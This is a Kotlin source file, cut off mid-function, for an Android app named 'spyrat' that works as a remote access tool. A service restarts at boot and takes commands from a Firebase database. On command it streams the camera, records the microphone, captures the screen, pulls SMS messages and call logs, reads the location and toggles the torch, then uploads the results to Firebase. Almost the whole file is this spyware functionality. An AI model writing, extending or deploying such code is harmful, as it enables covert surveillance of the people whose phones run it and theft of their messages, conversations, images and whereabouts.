package com.venice.spyrat

import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.ImageFormat
import android.graphics.PixelFormat
import android.graphics.Rect
import android.graphics.YuvImage
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Base64
import android.util.DisplayMetrics
import android.view.WindowManager
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageProxy
import androidx.camera.core.resolutionselector.ResolutionSelector
import androidx.camera.core.resolutionselector.ResolutionStrategy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import androidx.lifecycle.LifecycleService
import com.google.android.gms.location.LocationServices
import com.google.firebase.database.ChildEventListener
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.DatabaseReference
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.storage.FirebaseStorage
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.tasks.await
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.UUID
import java.util.concurrent.Executors

/* ---------- small helpers ---------- */

object Prefs {
    private fun sp(c: Context) = c.getSharedPreferences("spyrat", Context.MODE_PRIVATE)
    fun id(c: Context): String {
        val p = sp(c)
        var v = p.getString("id", null)
        if (v == null) {
            v = UUID.randomUUID().toString().replace("-", "").take(12)
            p.edit().putString("id", v).apply()
        }
        return v
    }
    fun role(c: Context) = sp(c).getString("role", "") ?: ""
    fun setRole(c: Context, r: String) = sp(c).edit().putString("role", r).apply()
    fun target(c: Context) = sp(c).getString("target", "") ?: ""
    fun setTarget(c: Context, t: String) = sp(c).edit().putString("target", t).apply()
}

object Util {
    const val CH = "agent"
    fun notif(c: Context, text: String): Notification {
        val nm = c.getSystemService(NotificationManager::class.java)
        nm.createNotificationChannel(
            NotificationChannel(CH, "Agent", NotificationManager.IMPORTANCE_LOW)
        )
        val pi = PendingIntent.getActivity(
            c, 0, Intent(c, MainActivity::class.java),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        return NotificationCompat.Builder(c, CH)
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .setContentTitle("Spyrat")
            .setContentText(text)
            .setOngoing(true)
            .setContentIntent(pi)
            .build()
    }
    fun battery(c: Context): Int =
        (c.getSystemService(BatteryManager::class.java))
            .getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    fun name() = "${Build.MANUFACTURER} ${Build.MODEL}"
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (Prefs.role(context) == "agent") {
            ContextCompat.startForegroundService(context, Intent(context, AgentService::class.java))
        }
    }
}

object Collectors {
    fun sms(ctx: Context): List<Map<String, Any?>> {
        val out = ArrayList<Map<String, Any?>>()
        ctx.contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE, Telephony.Sms.TYPE),
            null, null, Telephony.Sms.DATE + " DESC LIMIT 400"
        )?.use { c ->
            while (c.moveToNext() && out.size < 400) out.add(
                mapOf("addr" to c.getString(0), "body" to c.getString(1),
                    "date" to c.getLong(2), "type" to c.getInt(3))
            )
        }
        return out
    }
    fun calls(ctx: Context): List<Map<String, Any?>> {
        val out = ArrayList<Map<String, Any?>>()
        ctx.contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE,
                CallLog.Calls.DURATION, CallLog.Calls.CACHED_NAME),
            null, null, CallLog.Calls.DATE + " DESC LIMIT 300"
        )?.use { c ->
            while (c.moveToNext() && out.size < 300) out.add(
                mapOf("num" to c.getString(0), "type" to c.getInt(1), "date" to c.getLong(2),
                    "dur" to c.getLong(3), "name" to c.getString(4))
            )
        }
        return out
    }
}

/* ---------- camera ---------- */

class ForeverOwner : LifecycleOwner {
    private val reg = LifecycleRegistry(this)
    init { reg.currentState = Lifecycle.State.RESUMED }
    override val lifecycle: Lifecycle get() = reg
}

class CameraStreamer(private val ctx: Context, private val onFrame: (ByteArray) -> Unit) {
    private val owner = ForeverOwner()
    private val exec = Executors.newSingleThreadExecutor()
    private var provider: ProcessCameraProvider? = null
    private var front = false
    private var last = 0L

    fun start(f: Boolean) {
        front = f
        val fut = ProcessCameraProvider.getInstance(ctx)
        fut.addListener({
            try { val p = fut.get(); provider = p; bind(p) } catch (_: Exception) {}
        }, ContextCompat.getMainExecutor(ctx))
    }

    fun flip() { front = !front; provider?.let { bind(it) } }

    private fun bind(p: ProcessCameraProvider) {
        val a = ImageAnalysis.Builder()
            .setResolutionSelector(
                ResolutionSelector.Builder().setResolutionStrategy(
                    ResolutionStrategy(android.util.Size(640, 480),
                        ResolutionStrategy.FALLBACK_RULE_CLOSEST_HIGHER_THEN_LOWER)
                ).build()
            )
            .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
            .build()
        a.setAnalyzer(exec) { img ->
            try {
                val now = System.currentTimeMillis()
                if (now - last >= 400) {
                    last = now
                    toJpeg(img)?.let(onFrame)
                }
            } catch (_: Exception) {
            } finally { img.close() }
        }
        try {
            p.unbindAll()
            p.bindToLifecycle(
                owner,
                CameraSelector.Builder().requireLensFacing(
                    if (front) CameraSelector.LENS_FACING_FRONT else CameraSelector.LENS_FACING_BACK
                ).build(),
                a
            )
        } catch (_: Exception) {}
    }

    private fun toJpeg(img: ImageProxy): ByteArray? {
        val w = img.width
        val h = img.height
        if (w <= 0 || h <= 0) return null
        val ySize = w * h
        val buf = ByteArray(ySize + ySize / 2)
        val y = img.planes[0]
        var p = 0
        for (r in 0 until h) {
            val b = r * y.rowStride
            for (c in 0 until w) buf[p++] = y.buffer.get(b + c * y.pixelStride)
        }
        val u = img.planes[1]
        val v = img.planes[2]
        for (r in 0 until h / 2) {
            val vb = r * v.rowStride
            val ub = r * u.rowStride
            for (c in 0 until w / 2) {
                buf[p++] = v.buffer.get(vb + c * v.pixelStride)
                buf[p++] = u.buffer.get(ub + c * u.pixelStride)
            }
        }
        val out = ByteArrayOutputStream()
        YuvImage(buf, ImageFormat.NV21, w, h, null).compressToJpeg(Rect(0, 0, w, h), 45, out)
        return out.toByteArray()
    }

    fun stop() {
        try { provider?.unbindAll() } catch (_: Exception) {}
        provider = null
    }
}

/* ---------- mic ---------- */

class AudioStreamer(private val ctx: Context, private val onSeg: (File, Long) -> Unit) {
    private val h = Handler(Looper.getMainLooper())
    private var rec: MediaRecorder? = null
    private var running = false
    private var seq = 0L

    private val cycle = object : Runnable {
        override fun run() {
            if (!running) return
            try {
                val f = File(ctx.cacheDir, "s${System.currentTimeMillis()}.m4a")
                val r = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(ctx)
                        else @Suppress("DEPRECATION") MediaRecorder()
                r.setAudioSource(MediaRecorder.AudioSource.MIC)
                r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                r.setAudioChannels(1)
                r.setAudioSamplingRate(16000)
                r.setAudioEncodingBitRate(24000)
                r.setOutputFile(f.absolutePath)
                r.prepare()
                r.start()
                rec = r
                h.postDelayed({
                    try { r.stop() } catch (_: Exception) {}
                    try { r.release() } catch (_: Exception) {}
                    if (rec === r) rec = null
                    if (running && f.length() > 0) onSeg(f, seq++)
                    if (running) cycle.run()
                }, 3000)
            } catch (_: Exception) { running = false }
        }
    }

    fun start() { if (!running) { running = true; h.post(cycle) } }
    fun stop() {
        running = false
        h.removeCallbacksAndMessages(null)
        try { rec?.stop() } catch (_: Exception) {}
        try { rec?.release() } catch (_: Exception) {}
        rec = null
    }
}

/* ---------- screen capture ---------- */

class ScreenCaptureService : Service() {
    companion object {
        const val ACTION_START = "start"
        const val ACTION_CAPTURE = "capture"
        const val EXTRA_CODE = "code"
        const val EXTRA_DATA = "data"
        var alive = false
    }

    private var projection: MediaProjection? = null
    private var display: VirtualDisplay? = null
    private var reader: ImageReader? = null
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())

    override fun onBind(i: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_START -> {
                ServiceCompat.startForeground(
                    this, 2, Util.notif(this, "Screen capture ready"),
                    if (Build.VERSION.SDK_INT >= 29)
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION else 0
                )
                val code = intent.getIntExtra(EXTRA_CODE, Activity.RESULT_OK)
                @Suppress("DEPRECATION")
                val data = intent.getParcelableExtra<Intent>(EXTRA_DATA)
                if (data != null) setup(code, data)
            }
            ACTION_CAPTURE -> capture()
        }
        return START_STICKY
    }

    private fun setup(code: Int, data: Intent) {
        projection = getSystemService(MediaProjectionManager::class.java).getMediaProjection(code, data)
        val dm = DisplayMetrics()
        @Suppress("DEPRECATION")
        getSystemService(WindowManager::class.java).defaultDisplay.getRealMetrics(dm)
        val w = (dm.widthPixels / 2).coerceAtLeast(2)
        val h = (dm.heightPixels / 2).coerceAtLeast(2)
        reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2)
        display = projection?.createVirtualDisplay(
            "spyrat", w, h, dm.densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader?.surface, null, null
        )
        alive = true
    }

    private fun capture() {
        val r = reader ?: return
        scope.launch {
            try {
                var img = r.acquireLatestImage()
                var t = 0
                while (img == null && t < 25) { Thread.sleep(60); img = r.acquireLatestImage(); t++ }
                if (img == null) return@launch
                val plane = img.planes[0]
                val w = img.width
                val h = img.height
                val pad = (plane.rowStride - plane.pixelStride * w) / plane.pixelStride
                val bmp = Bitmap.createBitmap(w + pad, h, Bitmap.Config.ARGB_8888)
                bmp.copyPixelsFromBuffer(plane.buffer)
                val cut = Bitmap.createBitmap(bmp, 0, 0, w, h)
                val bos = ByteArrayOutputStream()
                cut.compress(Bitmap.CompressFormat.JPEG, 60, bos)
                img.close()
                bmp.recycle()
                cut.recycle()

                val id = Prefs.id(this@ScreenCaptureService)
                val ref = FirebaseStorage.getInstance().reference
                    .child("devices").child(id).child("screen")
                    .child("${System.currentTimeMillis()}.jpg")
                ref.putBytes(bos.toByteArray()).await()
                val url = ref.downloadUrl.await().toString()
                FirebaseDatabase.getInstance().reference
                    .child("devices").child(id).child("screen").child("latest")
                    .setValue(mapOf("url" to url, "ts" to System.currentTimeMillis()))
            } catch (_: Exception) {}
        }
    }

    override fun onDestroy() {
        alive = false
        try { display?.release() } catch (_: Exception) {}
        try { reader?.close() } catch (_: Exception) {}
        try { projection?.stop() } catch (_: Exception) {}
        super.onDestroy()
    }
}

/* ---------- the agent ---------- */

class AgentService : LifecycleService() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private lateinit var dev: DatabaseReference
    private lateinit var id: String
    private var cam: CameraStreamer? = null
    private var audio: AudioStreamer? = null

    override fun onCreate() {
        super.onCreate()
        id = Prefs.id(this)
        dev = FirebaseDatabase.getInstance().reference.child("devices").child(id)

        ServiceCompat.startForeground(
            this, 1, Util.notif(this, "Agent online"),
            if (Build.VERSION.SDK_INT >= 29)
                android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC else 0
        )

        dev.child("info").child("online").onDisconnect().setValue(false)
        listen()
        heartbeat()
    }

    private fun listen() {
        dev.child("cmds").addChildEventListener(object : ChildEventListener {
            override fun onChildAdded(s: DataSnapshot, p: String?) {
                val type = s.child("type").getValue(String::class.java) ?: return
                val arg = s.child("arg").getValue(String::class.java) ?: ""
                val key = s.key ?: return
                scope.launch { run(type, arg, key) }
            }
            override fun onChildChanged(s: DataSnapshot, p: String?) {}
            override fun onChildRemoved(s: DataSnapshot) {}
            override fun onChildMoved(s: DataSnapshot, p: String?) {}
            override fun onCancelled(e: DatabaseError) {}
        })
    }

    private fun heartbeat() {
        scope.launch {
            while (true) {
                try {
                    dev.child("info").setValue(
                        mapOf("name" to Util.name(), "android" to Build.VERSION.RELEASE,
                            "battery" to Util.battery(this@AgentService), "online" to true,
                            "ts" to System.currentTimeMillis())
                    )
                } catch (_: Exception) {}
                delay(20000)
            }
        }
    }

    private fun report(key: String, ok: Boolean, data: String = "") {
        dev.child("results").child(key)
            .setValue(mapOf("ok" to ok, "data" to data, "ts" to System.currentTimeMillis()))
        dev.child("cmds").child(key).removeValue()
    }

    private fun torch(on: Boolean): Boolean = try {
        val cm = getSystemService(CameraManager::class.java)
        val cid = cm.cameraIdList.firstOrNull {
            cm.getCameraCharacteristics(it).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
        }
        if (cid == null) false else { cm.setTorchMode(cid, on); true }
    } catch (_: Exception) { false }

    private suspend fun run(type: String, arg: String, key: String) {
        when (type) {
            "torch_on" -> report(key, torch(true))
            "torch_off" -> report(key, torch(false))
            "cam_start" -> {
                if (cam == null) {
                    cam = CameraStreamer(applicationContext) { j ->
                        dev.child("cam").setValue(
                            mapOf("f" to Base64.encodeToString(j, Base64.NO_WRAP),
                                "ts" to System.currentTimeMillis())
                        )
                    }
                    cam?.start(arg == "front")
                }
                report(key, true)
            }
            "cam_stop" -> { cam?.stop(); cam = null; report(key, true) }
            "cam_switch" -> { cam?.flip(); report(key, true) }
            "shot" -> {
                if (!ScreenCaptureService.alive) report(key, false, "screen capture not enabled")
                else {
                    startService(Intent(this, ScreenCaptureService::class.java)
                        .setAction(ScreenCaptureService.ACTION_CAPTURE))
                    report(key, true)
                }
            }
            "mic_start" -> {
                if (audio == null) {
                    audio = AudioStreamer(applicationContext) { f, s -> upload(f, s) }
                    audio?.start()
                }
                report(key, true)
            }
            "mic_stop" -> { audio?.stop(); audio = null; report(key, true) }
            "sms" -> { val l = Collectors.sms(this); dev.child("sms").setValue(l); report(key, true, "${l.size}") }
            "calls" -> { val l = Collectors.calls(this); dev.child("calls").setValue(l); report(key, true, "${l.size}") }
            "loc" -> {
                val loc = try {
                    LocationServices.getFusedLocationProviderClient(this).lastLocation.await()
                } catch (_: Exception) { null }
                if (loc == null) report(key, false, "no fix")
                else {
                    dev.child("loc").setValue(mapOf("lat" to loc.latitude, "lon" to loc.longitude,
                        "acc" to loc.accuracy, "ts" to System.currentTimeMillis()))
                    report(key, true, "${loc.latitude},${loc.longitude}")
                }
            }
            else -> report(key, false, "unknown")
        }
    }

    private fun upload(f: File, s: Long) {
        scope.launch {
            try {
                val ref = FirebaseStorage.getInstance().reference
                    .child("devices").child(id).child("audio").child(String.format("%08d.m4a", s))
                ref.putFile(
